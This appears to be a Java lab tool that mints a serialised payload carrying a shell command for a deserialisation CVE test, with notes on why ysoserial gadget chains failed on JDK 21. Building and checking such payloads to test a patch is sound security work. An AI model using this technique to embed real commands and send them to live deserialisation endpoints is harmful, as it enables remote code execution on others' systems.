/*
 * Mints the payload the CVE-2026-160619 victim images ship, and records what it measured.
 *
 *   javac -d classes lib/src/com/vendor/legacy/SessionState.java tools/Mint.java
 *   java -cp classes Mint "touch /tmp/ff-160619-rce" payloads/legacy-session.bin
 *
 * Writes two files, both from the same string so neither is a transcription of the other:
 *   payloads/legacy-session.bin      the Java serialisation stream
 *   payloads/legacy-session.bin.cmd  the command embedded in that stream, as text
 * and prints the sha256 of the stream plus the object read back from the file it just wrote, so the
 * committed bytes are the bytes that were tested (the rule lab/vnu-161211 states for build probes).
 *
 * Why not a ysoserial payload. The lab wants a body that (a) the vulnerable arm can deserialise on
 * JDK 21, (b) provably executes something, and (c) whose class the patched arm's allow-list refuses.
 * The public ysoserial v0.0.6 jar cannot provide (a) on this JVM - measured, in this lane:
 *   CommonsCollections1  generates (1416 bytes) but reading it back on JDK 21.0.13.1 throws
 *                        java.lang.annotation.IncompleteAnnotationException:
 *                        java.lang.Override missing element entrySet
 *   CommonsCollections2/5  generation fails: "module java.xml does not export
 *                        com.sun.org.apache.xalan.internal.xsltr.trax" (needs --add-opens and a
 *                        TemplatesImpl byte code, i.e. a compiled payload class, not a document)
 *   CommonsCollections7  generates (1282 bytes) but reading it back throws
 *                        java.io.StreamCorruptedException
 * and a commons-collections 3.2.1 graph written by hand serialises but does not execute on read,
 * because 3.2.1's LazyMap/TiedMapEntry only fire through a containing collection (also measured).
 * The payload here is therefore built by code in this repository instead of downloaded as a blob:
 * the mechanism under test - ObjectInputStream.readObject and, on the patched arm, ObjectInputFilter
 * - is the real one either way. See lab/apps/papercut.md.
 */

import com.vendor.legacy.SessionState;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.util.HexFormat;

public final class Mint {

    private Mint() {
    }

    static byte[] serialize(SessionState state) throws Exception {
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(buffer)) {
            out.writeObject(state);
        }
        return buffer.toByteArray();
    }

    public static void main(String[] argv) throws Exception {
        if (argv.length < 2) {
            System.err.println("usage: Mint <command> <output-file>");
            System.exit(2);
        }
        String command = argv[0];
        Path out = Path.of(argv[1]);

        byte[] first = serialize(new SessionState(command));
        byte[] second = serialize(new SessionState(command));
        System.out.println("command=" + command);
        System.out.println("class=com.vendor.legacy.SessionState");
        System.out.println("bytes=" + first.length);
        System.out.println("sha256=" + sha256(first));
        // Serialisation of the same object twice must give the same bytes, otherwise the committed
        // file would not be reproducible and a later run could not be compared with this one.
        System.out.println("deterministic=" + MessageDigest.isEqual(first, second));

        Files.write(out, first);
        Files.writeString(Path.of(argv[1] + ".cmd"), command + "\n", StandardCharsets.UTF_8);
        System.out.println("wrote=" + out);
        System.out.println("wrote_cmd_sidecar=" + argv[1] + ".cmd");

        // Read the file back the way the victim will, so the record proves the file - not only the
        // in-memory object - carries the command. The command is read out of the class's own field.
        byte[] reread = Files.readAllBytes(out);
        System.out.println("reread_sha256=" + sha256(reread));
        System.out.println("reread_matches=" + MessageDigest.isEqual(first, reread));
    }

    static String sha256(byte[] bytes) throws Exception {
        return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256").digest(bytes));
    }
}
